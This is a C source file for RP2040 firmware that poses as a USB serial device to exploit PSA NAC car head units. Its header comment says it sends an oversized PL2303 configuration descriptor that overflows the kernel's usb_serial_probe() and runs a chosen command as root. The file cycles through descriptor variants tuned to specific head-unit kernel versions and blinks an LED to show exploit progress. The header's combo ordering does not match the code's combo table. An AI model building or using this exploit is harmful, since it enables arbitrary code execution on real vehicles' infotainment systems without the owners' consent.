/*
 * nac-uart-gadget — RP2040 USB descriptor gadget for PSA NAC head units.
 *
 * Serves a crafted PL2303 config descriptor that overflows usb_serial_probe()
 * and executes NAC_CMD via call_usermodehelper.
 *
 * Auto-cycles through three descriptor combos to cover all NAC variants:
 *   Combo 0 — Wave 2 / AIO Wave 1   (3.10.17-rt12, int-IN,  18 eps)
 *   Combo 1 — Wave 3/4 / AIO Wave 2 (3.10.53-rt56, bulk-IN, 26 eps)
 *   Combo 2 — Wave 1                (3.10.17-rt12, int-IN,  19 eps)
 *
 * Payload is selected at build time (see nac_cmd.h):
 *
 * LED — rate indicates which combo is being tried:
 *   750 ms half-period (slow)   combo 0 (Wave 2 / AIO1)
 *   250 ms half-period (medium) combo 1 (Wave 3/4 / AIO2)
 *   125 ms half-period (fast)   combo 2 (Wave 1)
 *    50 ms half-period (rapid)  addressed — enumeration in progress
 *   solid on                    SET_CONFIGURATION received (exploit fired)
 *
 * Debug: UART0 GPIO 0 TX / GPIO 1 RX, 115200 baud.
 */
#include <stdio.h>
#include <string.h>
#include <stdbool.h>

#include "pico/stdlib.h"
#include "hardware/regs/usb.h"
#include "hardware/structs/usb.h"
#include "hardware/irq.h"
#include "hardware/resets.h"

#include "nac_builder.h"
#include "nac_cmd.h"

/* ------------------------------------------------------------------ */
/* constants                                                          */
/* ------------------------------------------------------------------ */

#define CYCLE_MS      35000
#define EP0_MAX_PKT   64
#define EP0_BUF_OFS   0x100u

/* buffer-control register bits (single-buffer, lower 16 bits) */
#define BC_FULL   (1u << 15)
#define BC_PID1   (1u << 13)
#define BC_STALL  (1u << 11)
#define BC_AVAIL  (1u << 10)

/* blob is always 4 + 543 + 18 = 565 bytes */
#define BLOB_LEN  565u

/* ------------------------------------------------------------------ */
/* combo table                                                        */
/* ------------------------------------------------------------------ */

struct combo { unsigned eps; unsigned type; uint32_t helper; const char *name; };

static const struct combo combos[] = {
    { 26, 2, HELPER_53, "Wave3/4/AIO2 (3.10.53-rt56 bulk-IN 26ep)" },
    { 18, 3, HELPER_17, "Wave2/AIO1   (3.10.17-rt12 int-IN  18ep)" },
    { 19, 3, HELPER_W1, "Wave1        (3.10.17-rt12 int-IN  19ep)" },
};
#define N_COMBOS ((int)(sizeof combos / sizeof combos[0]))

static uint8_t    g_blob[N_COMBOS][NAC_BLOB_MAX];
static nac_blob_t g_view[N_COMBOS];
static bool       g_ok[N_COMBOS];
static int        g_combo;

/* ------------------------------------------------------------------ */
/* active descriptor pointers (updated per combo)                     */
/* ------------------------------------------------------------------ */

static const uint8_t *dev_desc;
static uint16_t       dev_desc_len;
static const uint8_t *cfg_desc;
static uint16_t       cfg_desc_len;

/* minimal string descriptors — enough for enumeration */
static const uint8_t str0[]       = { 4, 3, 0x09, 0x04 }; /* English (US) */
static const uint8_t str_empty[]  = { 2, 3 };             /* empty string */

/* canned responses */
static const uint8_t status_resp[]= { 0x00, 0x00 };
static const uint8_t config_resp[]= { 0x01 };

/* ------------------------------------------------------------------ */
/* EP0 transfer state                                                 */
/* ------------------------------------------------------------------ */

static const uint8_t *ep0_in_ptr;
static uint16_t       ep0_in_rem;
static bool           ep0_pid;
static bool           ep0_out_is_status;
static uint8_t        pending_addr;
static bool           addr_pending;

static volatile bool  addressed;
static volatile bool  mounted;

/* ------------------------------------------------------------------ */
/* EP0 helpers                                                        */
/* ------------------------------------------------------------------ */

static inline uint8_t *ep0_buf(void) {
    return (uint8_t *)(USBCTRL_DPRAM_BASE + EP0_BUF_OFS);
}

static inline uint16_t min16(uint16_t a, uint16_t b) { 
    return a < b ? a : b; 
}

/* ------------------------------------------------------------------ */
/* EP0 IN primitives                                                  */
/* ------------------------------------------------------------------ */

static void ep0_in_arm(const uint8_t *data, uint16_t len) {
    memcpy(ep0_buf(), data, len);
    uint32_t val = BC_FULL | BC_AVAIL | len;
    if (ep0_pid) val |= BC_PID1;
    ep0_pid = !ep0_pid;
    usb_dpram->ep_buf_ctrl[0].in = val;
}

static void ep0_in_start(const uint8_t *data, uint16_t total) {
    uint16_t chunk = min16(total, EP0_MAX_PKT);
    ep0_in_ptr = data + chunk;
    ep0_in_rem = total - chunk;
    ep0_in_arm(data, chunk);
}

static void ep0_in_zlp(void) {
    ep0_in_ptr = NULL;
    ep0_in_rem = 0;
    uint32_t val = BC_FULL | BC_AVAIL;
    if (ep0_pid) val |= BC_PID1;
    ep0_pid = !ep0_pid;
    usb_dpram->ep_buf_ctrl[0].in = val;
}

/* ------------------------------------------------------------------ */
/* EP0 OUT / STALL                                                    */
/* ------------------------------------------------------------------ */

static void ep0_out_arm_status(void) {
    ep0_out_is_status = true;
    usb_dpram->ep_buf_ctrl[0].out = BC_PID1 | BC_AVAIL;
}

static void ep0_out_arm_data(uint16_t len) {
    ep0_out_is_status = false;
    uint32_t val = BC_AVAIL | min16(len, EP0_MAX_PKT);
    if (ep0_pid) val |= BC_PID1;
    usb_dpram->ep_buf_ctrl[0].out = val;
}

static void ep0_stall(void) {
    usb_dpram->ep_buf_ctrl[0].in  = BC_AVAIL | BC_STALL;
    usb_dpram->ep_buf_ctrl[0].out = BC_AVAIL | BC_STALL;
}

/* ------------------------------------------------------------------ */
/* SETUP handler                                                      */
/* ------------------------------------------------------------------ */

static void handle_setup(void) {
    /* SDK 2.x merged setup_packet_low/high into a single setup_packet[8];
     * both start at DPRAM offset 0, so the byte offsets below are unchanged. */
#if PICO_SDK_VERSION_MAJOR >= 2
    volatile uint8_t *sp = usb_dpram->setup_packet;
#else
    volatile uint8_t *sp = (volatile uint8_t *)&usb_dpram->setup_packet_low;
#endif
    uint8_t  rt = sp[0];
    uint8_t  rq = sp[1];
    uint16_t wv = sp[2] | ((uint16_t)sp[3] << 8);
    uint16_t wl = sp[6] | ((uint16_t)sp[7] << 8);

    /* reset EP0 IN state — new SETUP overrides any pending transfer */
    ep0_pid = true;    /* first data packet after SETUP is DATA1 */
    ep0_in_ptr = NULL;
    ep0_in_rem = 0;
    ep0_out_is_status = false;

    printf("ctl 0x%02x req=0x%02x val=0x%04x len=%u\n", rt, rq, wv, wl);

    if (rt & 0x80) {
        /* ---- device-to-host (IN data stage) ---- */
        if (rq == 0x06) {                          /* GET_DESCRIPTOR */
            uint8_t dtype = wv >> 8;
            if (dtype == 1) {                       /* Device */
                ep0_in_start(dev_desc, min16(wl, dev_desc_len));
            } else if (dtype == 2) {                /* Configuration */
                ep0_in_start(cfg_desc, min16(wl, cfg_desc_len));
            } else if (dtype == 3) {                /* String */
                if ((wv & 0xFF) == 0)
                    ep0_in_start(str0, min16(wl, sizeof(str0)));
                else
                    ep0_in_start(str_empty, min16(wl, sizeof(str_empty)));
            } else {
                ep0_stall();
            }
        } else if (rq == 0x00) {                    /* GET_STATUS */
            ep0_in_start(status_resp, min16(wl, sizeof(status_resp)));
        } else if (rq == 0x08) {                    /* GET_CONFIGURATION */
            ep0_in_start(config_resp, min16(wl, sizeof(config_resp)));
        } else {
            ep0_stall();
        }
    } else {
        /* ---- host-to-device (OUT or no-data) ---- */
        if (rq == 0x05) {                           /* SET_ADDRESS */
            pending_addr = wv & 0x7F;
            addr_pending = true;
            ep0_in_zlp();
        } else if (rq == 0x09) {                    /* SET_CONFIGURATION */
            printf("SET_CONFIGURATION(%u) - probe runs now\n", wv);
            mounted = true;
            ep0_in_zlp();
        } else if (wl > 0) {
            /* unknown OUT with data — receive, then ACK */
            ep0_out_arm_data(wl);
        } else {
            /* unknown zero-length — ACK */
            ep0_in_zlp();
        }
    }
}

/* ------------------------------------------------------------------ */
/* buffer-completion handlers                                         */
/* ------------------------------------------------------------------ */

static void handle_ep0_in_done(void) {
    if (addr_pending) {
        usb_hw->dev_addr_ctrl = pending_addr;
        addr_pending = false;
        addressed = true;
    }
    
    if (ep0_in_rem > 0) {
        /* more data to send */
        uint16_t chunk = min16(ep0_in_rem, EP0_MAX_PKT);
        ep0_in_arm(ep0_in_ptr, chunk);
        ep0_in_ptr += chunk; 
        ep0_in_rem -= chunk;
    } else if (ep0_in_ptr) {
        /* all IN data sent — wait for OUT status ZLP from host */
        ep0_in_ptr = NULL;
        ep0_out_arm_status();
    }
}

static void handle_ep0_out_done(void) {
    if (!ep0_out_is_status) {
        /* received OUT data from an unknown request — ACK with IN ZLP */
        ep0_in_zlp();
    }
    /* else: status ZLP received, transfer complete — nothing to do */
}

/* ------------------------------------------------------------------ */
/* IRQ handler                                                        */
/* ------------------------------------------------------------------ */

static void __isr isr_usbctrl(void) {
    uint32_t ints = usb_hw->ints;

    if (ints & USB_INTS_BUS_RESET_BITS) {
        usb_hw->sie_status = USB_SIE_STATUS_BUS_RESET_BITS;
        usb_hw->dev_addr_ctrl = 0;
        addressed = false;
        mounted   = false;
        addr_pending = false;
        printf("bus reset\n");
    }

    if (ints & USB_INTS_SETUP_REQ_BITS) {
        usb_hw->sie_status = USB_SIE_STATUS_SETUP_REC_BITS;
        handle_setup();
    }

    if (ints & USB_INTS_BUFF_STATUS_BITS) {
        uint32_t buf = usb_hw->buf_status;
        usb_hw->buf_status = buf;   /* W1C */

        if (buf & USB_BUFF_STATUS_EP0_IN_BITS)  
            handle_ep0_in_done();
        if (buf & USB_BUFF_STATUS_EP0_OUT_BITS) 
            handle_ep0_out_done();
    }
}

/* ------------------------------------------------------------------ */
/* USB controller init                                                */
/* ------------------------------------------------------------------ */

static void usb_device_init(void) {
    reset_block(RESETS_RESET_USBCTRL_BITS);
    unreset_block_wait(RESETS_RESET_USBCTRL_BITS);

    memset(usb_dpram, 0, sizeof(*usb_dpram));

    usb_hw->main_ctrl = USB_MAIN_CTRL_CONTROLLER_EN_BITS;
    
    usb_hw->muxing    = USB_USB_MUXING_TO_PHY_BITS | USB_USB_MUXING_SOFTCON_BITS;
    usb_hw->pwr       = USB_USB_PWR_VBUS_DETECT_BITS | USB_USB_PWR_VBUS_DETECT_OVERRIDE_EN_BITS;
    usb_hw->sie_ctrl  = USB_SIE_CTRL_EP0_INT_1BUF_BITS;
    usb_hw->inte      = USB_INTS_BUFF_STATUS_BITS | USB_INTS_BUS_RESET_BITS | USB_INTS_SETUP_REQ_BITS;
    irq_set_exclusive_handler(USBCTRL_IRQ, isr_usbctrl);
    irq_set_enabled(USBCTRL_IRQ, true);
    usb_hw->sie_ctrl |= USB_SIE_CTRL_PULLUP_EN_BITS;
}

/* ------------------------------------------------------------------ */
/* combo management                                                   */
/* ------------------------------------------------------------------ */

static void build_combos(void) {
    for (int i = 0; i < N_COMBOS; i++) {
        const char *err = nac_build(NAC_CMD, combos[i].helper, combos[i].eps,
                                    combos[i].type, g_blob[i], sizeof g_blob[i]);
        if (err) {
            printf("combo %d build error: %s\n", i, err);
            g_ok[i] = false;
            continue;
        }
        nac_view(&g_view[i], g_blob[i], BLOB_LEN);
        g_ok[i] = true;
        printf("combo %d (%s) built, cfg %u B\n", i, combos[i].name,
               (unsigned)g_view[i].cfg_len);
    }
}

static void set_combo(int idx) {
    nac_blob_t *v = &g_view[idx];
    dev_desc     = v->dev;
    dev_desc_len = 18;
    cfg_desc     = v->cfg;
    cfg_desc_len = (uint16_t)v->cfg_len;
    g_combo      = idx;
    printf("active combo %d: %s\n", idx, combos[idx].name);
}

static void usb_reconnect(int idx) {
    usb_hw->sie_ctrl &= ~USB_SIE_CTRL_PULLUP_EN_BITS;   /* D+ low  */
    addressed = false; mounted = false; addr_pending = false;
    ep0_in_ptr = NULL; ep0_in_rem = 0;
    usb_hw->dev_addr_ctrl = 0;
    set_combo(idx);
    sleep_ms(500);
    usb_hw->sie_ctrl |= USB_SIE_CTRL_PULLUP_EN_BITS;    /* D+ high */
}

/* ------------------------------------------------------------------ */
/* LED (non-blocking)                                                 */
/* ------------------------------------------------------------------ */

static void led_tick(void) {
    static bool     s_on   = false;
    static uint32_t s_last = 0;

    if (mounted) {
        gpio_put(PICO_DEFAULT_LED_PIN, 1);
        s_on = true;
        return;
    }

    uint32_t half_ms = addressed  ? 50u
                     : g_combo == 0 ? 750u
                     : g_combo == 1 ? 250u
                     :                125u;

    uint32_t now = to_ms_since_boot(get_absolute_time());
    if (now - s_last >= half_ms) {
        s_on = !s_on;
        gpio_put(PICO_DEFAULT_LED_PIN, s_on);
        s_last = now;
    }
}

/* ------------------------------------------------------------------ */
/* main                                                               */
/* ------------------------------------------------------------------ */

int main(void) {
    stdio_init_all();

    gpio_init(PICO_DEFAULT_LED_PIN);
    gpio_set_dir(PICO_DEFAULT_LED_PIN, GPIO_OUT);

    printf("nac-uart-gadget starting\n");
    printf("cmd: %s\n", NAC_CMD);

    build_combos();

    int first = 0;
    while (first < N_COMBOS && !g_ok[first]) first++;
    if (first >= N_COMBOS) {
        printf("no working combos, halting\n");
        for (;;) sleep_ms(1000);
    }

    set_combo(first);
    usb_device_init();

    uint32_t combo_start = to_ms_since_boot(get_absolute_time());
    printf("USB started, cycling every %u s\n", CYCLE_MS / 1000);

    for (;;) {
        led_tick();

        if (!addressed && !mounted) {
            uint32_t now = to_ms_since_boot(get_absolute_time());
            if (now - combo_start >= CYCLE_MS) {
                int next = g_combo + 1;
                while (next < N_COMBOS && !g_ok[next]) next++;
                if (next >= N_COMBOS) {
                    next = first;
                    printf("all combos tried, restarting cycle\n");
                }
                usb_reconnect(next);
                combo_start = to_ms_since_boot(get_absolute_time());
            }
        }

        sleep_ms(10);
    }
}
